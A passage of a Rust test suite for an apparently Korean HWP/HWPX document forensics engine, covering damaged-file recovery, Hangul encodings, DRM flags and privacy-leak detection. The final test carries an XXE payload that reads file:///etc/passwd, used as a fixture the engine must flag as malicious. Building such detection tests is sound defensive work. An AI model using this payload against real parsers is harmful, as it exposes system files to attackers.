    broken_zip.extend_from_slice(&0u32.to_le_bytes()); // uncomp_size in DD
    broken_zip.extend_from_slice(&(sec_name.len() as u16).to_le_bytes());
    broken_zip.extend_from_slice(&0u16.to_le_bytes());
    broken_zip.extend_from_slice(sec_name);
    broken_zip.extend_from_slice(&sec_comp);
    // Data Descriptor (`PK\x07\x08` + crc32 + comp_size + uncomp_size)
    broken_zip.extend_from_slice(&[0x50, 0x4B, 0x07, 0x08]);
    broken_zip.extend_from_slice(&sec_crc.to_le_bytes());
    broken_zip.extend_from_slice(&(sec_comp.len() as u32).to_le_bytes());
    broken_zip.extend_from_slice(&(sec_xml.len() as u32).to_le_bytes());
    // Note: NO Central Directory and NO EOCD!

    let cfg = ForensicsConfig::forensic_recovery();
    let zip_carve = carve_zip_local_headers(&broken_zip, &cfg);
    assert_eq!(zip_carve.entries_recovered, 2);
    assert_eq!(zip_carve.crc_valid_count, 2);
    assert_eq!(zip_carve.data_descriptor_count, 1);
    assert_eq!(zip_carve.entries[1].name, "Contents/section0.xml");
    assert!(zip_carve.entries[1].data_descriptor_used);
    assert!(zip_carve.entries[1].crc_valid);

    let full = carve_damaged_document(&broken_zip, &cfg);
    assert_eq!(full.paragraphs.len(), 1);
    assert_eq!(full.paragraphs[0].text, "EOCD 없는 HWPX 복구 성공");
}

#[test]
fn test_14_truncated_utf16le_and_xml_fragment_repair() {
    // 1. Truncated UTF-16LE with Hangul + emoji surrogate pair + dangling high surrogate + odd byte
    let mut u16_buf = utf16le_bytes("한글🚀");
    u16_buf.extend_from_slice(&0xD83Du16.to_le_bytes()); // dangling high surrogate
    u16_buf.push(0x41); // odd trailing byte

    let rep = repair_truncated_utf16le(&u16_buf, true);
    assert!(rep.dropped_trailing_byte);
    assert_eq!(rep.repaired_surrogates, 1);
    assert_eq!(rep.text, "한글🚀\u{FFFD}");

    // 2. Truncated XML fragment with incomplete entity & truncated tag
    let broken_xml = b"<hs:sec><hp:p><hp:run><hp:t>Truncated text &amp; more &am";
    let xml_rep = repair_truncated_xml(broken_xml);
    assert!(xml_rep.was_modified);
    assert!(
        xml_rep
            .repaired_xml
            .ends_with("</hp:t></hp:run></hp:p></hs:sec>")
    );
    assert!(
        xml_rep
            .actions
            .iter()
            .any(|a| matches!(a, XmlRepairAction::DroppedIncompleteEntity(_)))
    );

    let broken_open = b"<HWPML><BODY><P attr=\"unclosed";
    let xml_rep2 = repair_truncated_xml(broken_open);
    assert_eq!(xml_rep2.repaired_xml, "<HWPML><BODY></BODY></HWPML>");
}

#[test]
fn test_15_hwp5_file_header_property_and_license_flags_decoding() {
    let flags = FileHeader::FLAG_COMPRESSED
        | FileHeader::FLAG_DISTRIBUTION
        | FileHeader::FLAG_XML_TEMPLATE
        | FileHeader::FLAG_CERT_DRM
        | FileHeader::FLAG_CCL
        | FileHeader::FLAG_TRACK_CHANGES
        | FileHeader::FLAG_KOGL;
    let lic = LicenseFlags::BIT_CCL_INFO
        | LicenseFlags::BIT_COPY_PROTECT
        | LicenseFlags::BIT_PRINT_PROTECT;
    let mut raw = build_file_header_bytes(
        DocumentVersion {
            major: 5,
            minor: 1,
            build: 0,
            revision: 1,
        },
        flags,
        lic,
        4,
        6, // KOR
    );
    raw[100] = 0x42; // hidden non-zero byte in reserved tail

    let decoded = decode_hwp5_file_header(&raw).expect("decode FileHeader");
    assert!(decoded.signature_valid);
    assert!(decoded.properties.compressed);
    assert!(decoded.properties.distribution);
    assert!(decoded.properties.has_xml_template);
    assert!(decoded.properties.cert_drm);
    assert!(decoded.properties.ccl);
    assert!(decoded.properties.track_changes);
    assert!(decoded.properties.kogl);
    assert!(!decoded.properties.encrypted);
    assert!(decoded.license.ccl_info);
    assert!(decoded.license.copy_protect);
    assert!(decoded.license.print_protect);
    assert!(decoded.license.has_any_restriction());
    assert_eq!(
        decoded.encrypt_version,
        EncryptVersionKind::Hwp5030AesSha256
    );
    assert_eq!(decoded.kogl.country_code, 6);
    assert!(decoded.kogl.country_label.contains("KOR"));
    assert_eq!(decoded.reserved_tail_non_zero_bytes, 1);
}

#[test]
fn test_16_viewtext_distribution_envelope_inspection_read_only() {
    // Build a spec-compliant /ViewText/Section0 stream via public encrypt_distribution_stream
    let plain_payload = vec![0x5Au8; 256];
    let seed = 0x1234_5678u32;
    let key = [0x11u8; 16];
    let vt_bytes = encrypt_distribution_stream(&plain_payload, seed, key).expect("encrypt vt");

    let env = inspect_viewtext_envelope("/ViewText/Section0", &vt_bytes).expect("inspect vt");
    assert!(env.has_distribute_record);
    assert_eq!(env.record_tag_id, tags::DISTRIBUTE_DOC_DATA);
    assert_eq!(env.seed, seed);
    assert_eq!(env.key_slot_offset, 4 + ((seed & 0x0F) as usize));
    assert_eq!(env.cipher_spec, "AES-128-ECB");
    assert!(env.is_aes_block_aligned);
    assert_eq!(env.ciphertext_len, 256);
    assert_eq!(env.envelope_sha256_hex.len(), 64);

    // Embed into HWP 5.0 CFB with FLAG_DISTRIBUTION set AND a stealth /Scripts/DefaultJScript
    let mut comp = cfb::CompoundFile::create(Cursor::new(Vec::new())).unwrap();
    let fh = build_file_header_bytes(
        DocumentVersion::default(),
        FileHeader::FLAG_COMPRESSED | FileHeader::FLAG_DISTRIBUTION,
        LicenseFlags::BIT_COPY_PROTECT | LicenseFlags::BIT_PRINT_PROTECT,
        0,
        0,
    );
    comp.create_stream("/FileHeader")
        .unwrap()
        .write_all(&fh)
        .unwrap();
    comp.create_storage("/ViewText").unwrap();
    comp.create_stream("/ViewText/Section0")
        .unwrap()
        .write_all(&vt_bytes)
        .unwrap();
    comp.create_storage("/Scripts").unwrap();
    comp.create_stream("/Scripts/DefaultJScript")
        .unwrap()
        .write_all(b"// stealth script")
        .unwrap();
    let cfb_bytes = comp.into_inner().into_inner();

    let cfg = ForensicsConfig::default();
    let drm = inspect_drm_and_distribution(&cfb_bytes, &cfg);
    assert!(
        drm.file_header
            .as_ref()
            .is_some_and(|h| h.properties.distribution)
    );
    assert_eq!(drm.viewtext_envelopes.len(), 1);
    assert!(
        drm.findings.iter().any(|f| f.id == "FOR-DRM-006"),
        "expected stealth /Scripts/ mismatch finding"
    );
}

#[test]
fn test_17_privacy_audit_author_path_printer_history_and_pii_leaks() {
    assert!(is_valid_korean_rrn("900101-1234568"));
    assert!(!is_valid_korean_rrn("900101-1234567"));
    assert!(!is_valid_korean_rrn("901301-1234568")); // invalid month 13

    let mut comp = cfb::CompoundFile::create(Cursor::new(Vec::new())).unwrap();
    let fh = build_file_header_bytes(DocumentVersion::default(), 0, 0, 0, 0);
    comp.create_stream("/FileHeader")
        .unwrap()
        .write_all(&fh)
        .unwrap();

    let sum = build_ole_summary_props("홍길동", "김철수", "내부 검토용 초안");
    comp.create_stream("/\x05HwpSummaryInformation")
        .unwrap()
        .write_all(&sum)
        .unwrap();

    comp.create_storage("/DocHistory").unwrap();
    comp.create_stream("/DocHistory/VersionLog")
        .unwrap()
        .write_all(b"old_draft_v1")
        .unwrap();

    let prv_text = utf16le_bytes(
        "Path: C:\\Users\\alice\\Desktop\\secret.hwp  Printer: HP LaserJet Pro 400\n\
         Contact: alice@corp.example 010-1234-5678 192.168.10.42 900101-1234568",
    );
    comp.create_stream("/PrvText")
        .unwrap()
        .write_all(&prv_text)
        .unwrap();

    let cfb_bytes = comp.into_inner().into_inner();
    let audit = audit_privacy_leaks(&cfb_bytes, &ForensicsConfig::default());

    assert!(audit.detected_authors.contains(&"홍길동".to_string()));
    assert!(audit.detected_authors.contains(&"김철수".to_string()));
    assert_eq!(audit.history_streams.len(), 1);
    assert!(audit.has_preview_text);
    assert!(!audit.detected_paths.is_empty());
    assert!(!audit.detected_printers.is_empty());
    assert!(
        audit
            .leaks
            .iter()
            .any(|l| l.kind == PrivacyLeakKind::KoreanRrn && l.masked_value == "900101-*******")
    );
    assert!(
        audit
            .leaks
            .iter()
            .any(|l| l.kind == PrivacyLeakKind::InternalIpAddress)
    );
    assert!(
        audit
            .leaks
            .iter()
            .any(|l| l.kind == PrivacyLeakKind::EmailAddress && l.masked_value.contains("***@"))
    );
    assert!(
        audit
            .leaks
            .iter()
            .any(|l| l.kind == PrivacyLeakKind::PhoneNumber && l.masked_value.contains("****"))
    );
    assert!(audit.privacy_risk_score > 0);
}

#[test]
fn test_18_kssm_johab_all_11172_modern_hangul_syllables_roundtrip() {
    // Verify canonical spec vectors first
    assert_eq!(encode_johab_char('가'), Some(0x8861));
    assert_eq!(encode_johab_char('한'), Some(0xD065));
    assert_eq!(encode_johab_char('힣'), Some(0xD3BD));

    // Exhaustively round-trip ALL 11,172 modern Unicode Hangul syllables (U+AC00..=U+D7A3)
    let mut count = 0usize;
    for cp in 0xAC00u32..=0xD7A3u32 {
        let ch = char::from_u32(cp).expect("valid Hangul scalar");
        let code = encode_johab_char(ch).expect("every modern Hangul encodes to KSSM Johab");
        assert!(
            (0x8441..=0xD3FE).contains(&code),
            "code 0x{code:04X} for '{ch}' outside KSSM range"
        );
        assert!(
            is_valid_kssm_johab_code(code),
            "code 0x{code:04X} for '{ch}' must validate as KSSM Johab"
        );
        let syl = JohabSyllable::unpack(code).expect("unpack");
        assert_eq!(syl.pack(), code);
        assert_eq!(
            decode_johab_code(code),
            Some(JohabDecodeUnit::ModernSyllable(ch)),
            "round-trip mismatch for '{ch}' (0x{code:04X})"
        );
        count += 1;
    }
    assert_eq!(count, 11_172);
}

#[test]
fn test_19_kssm_johab_old_hangul_jamo_and_ksc5601_hanja_bridge() {
    // 1. Old Hangul Jamo sequences (Araea ㆍ U+119E, Bansiot ᅀ U+1140 / ᇫ U+11EB, Yesieung ᅌ U+114C)
    let araea_code =
        encode_johab_jamo_sequence(Some('\u{1106}'), Some('\u{119E}'), Some('\u{11EB}'))
            .expect("encode ᄆㆍᇫ");
    assert_eq!(
        decode_johab_code(araea_code),
        Some(JohabDecodeUnit::OldHangulJamo(
            "\u{1106}\u{119E}\u{11EB}".to_string()
        ))
    );

    let bansiot_code =
        encode_johab_jamo_sequence(Some('\u{1140}'), Some('\u{1161}'), None).expect("encode ᅀᅡ");
    assert_eq!(
        decode_johab_code(bansiot_code),
        Some(JohabDecodeUnit::OldHangulJamo(
            "\u{1140}\u{1161}".to_string()
        ))
    );

    // 2. Standalone Compatibility Jamo round-trip
    for jamo in ['ㄱ', 'ㅎ', 'ㅏ', 'ㅣ'] {
        let code = encode_johab_char(jamo).expect("compat jamo");
        assert_eq!(
            decode_johab_code(code),
            Some(JohabDecodeUnit::CompatJamo(jamo))
        );
    }

    // 3. KS C 5601 Hanja & Symbol Johab interleaving round-trip
    for hanja in ['韓', '國', '文', '書', '大', '民'] {
        let (row, col) = encode_ksc5601_char(hanja).expect("ksc5601 hanja");
        let j_code = ksc5601_pair_to_johab(row, col).expect("pair->johab");
        assert_eq!(johab_to_ksc5601_pair(j_code), Some((row, col)));
        assert_eq!(
            decode_johab_code(j_code),
            Some(JohabDecodeUnit::KscHanja(hanja))
        );
    }
    for sym in ['※', '★', '─', '＋'] {
        let j_code = encode_johab_char(sym).expect("ksc5601 sym");
        assert_eq!(
            decode_johab_code(j_code),
            Some(JohabDecodeUnit::KscSymbol(sym))
        );
    }

    // 4. Streaming mixed ASCII + Modern Hangul + Old Hangul + Hanja round-trip
    let mixed = "HWP 1.52 테스트 韓國 \u{1106}\u{119E}\u{11EB} ★";
    let encoded = encode_kssm_johab_bytes(mixed);
    let decoded = decode_kssm_johab_bytes(&encoded);
    assert_eq!(decoded, mixed);
}

#[test]
fn test_20_legacy_hwp1_hwp2_signature_escape_decode_and_full_engine_pipeline() {
    // 1. Synthesize legacy HWP 1.52 fixture with KSSM Johab + Hanja + Old Hangul + escape codes
    let mut legacy =
        synthesize_legacy_hwp1_fixture(&["훈민정음 韓國 문서", "옛한글 \u{1106}\u{119E} 시험"]);
    // Append ESC bold attribute + page break + text
    legacy.extend_from_slice(&[0x1B, b'B']);
    legacy.extend_from_slice(&encode_kssm_johab_bytes("굵은 글씨"));
    legacy.push(0x0C);
    legacy.extend_from_slice(&[0x0E, 0x0F]);

    let probe = probe_legacy_hwp(&legacy);
    assert_eq!(probe.detected_version, Some(LegacyHwpVersion::Hwp15(2)));
    assert!(probe.johab_likelihood.johab_score >= 0.80);
    assert_eq!(probe.johab_likelihood.probable_encoding, "KSSM-Johab");
    assert_eq!(probe.hanja_count, 2);
    assert!(probe.old_hangul_count >= 2);

    let extracted = extract_legacy_hwp_text(&legacy);
    assert_eq!(extracted.paragraphs.len(), 3);
    assert!(extracted.paragraphs[0].contains("훈민정음 韓國 문서"));
    assert!(extracted.paragraphs[2].contains("굵은 글씨"));
    assert!(
        extracted
            .tokens
            .iter()
            .any(|t| matches!(t, LegacyToken::FormatAttribute { code: b'B', .. }))
    );
    assert!(extracted.tokens.contains(&LegacyToken::PageBreak));
    let doc = extracted.to_document();
    assert_eq!(doc.sections[0].paragraphs.len(), 3);

    // 2. Full ParserForensicsEngine end-to-end pipeline (legacy + malicious HWPX)
    let engine = ParserForensicsEngine::with_defaults();
    let leg_report = engine.analyze(&legacy);
    assert_eq!(leg_report.container_kind, DetectedContainerKind::Hwp1Legacy);
    assert!(leg_report.legacy_probe.is_some());
    assert!(leg_report.to_json_pretty().is_ok());
    assert!(
        leg_report
            .to_markdown_summary()
            .contains("Document Forensics Report")
    );

    let xxe_hwpx = build_minimal_zip(&[
        ("mimetype", b"application/hwp+zip", false),
        (
            "Contents/section0.xml",
            br#"<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><hs:sec>&x;</hs:sec>"#,
            true,
        ),
    ]);
    let mal_report = engine.analyze(&xxe_hwpx);
    assert_eq!(mal_report.container_kind, DetectedContainerKind::HwpxZip);
    assert!(mal_report.has_critical_or_high());
    assert_eq!(
        mal_report.risk_summary.verdict,
        ForensicsVerdict::MaliciousOrExploit
    );
}
